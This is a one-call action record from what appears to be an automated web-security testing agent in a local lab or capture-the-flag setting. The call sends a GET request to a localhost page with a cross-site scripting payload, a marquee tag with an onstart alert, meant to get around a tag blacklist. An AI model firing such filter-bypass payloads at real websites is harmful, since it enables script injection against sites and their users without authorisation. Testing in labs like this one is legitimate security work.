# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check if \u003cmarquee\u003e tag is not in blacklist and onstart event fires","directly_call_identifier":"bypass_marquee_onstart","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u003cmarquee onstart=alert('XSS')\u003eXSS\u003c/marquee\u003e","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32785/page"}}
```

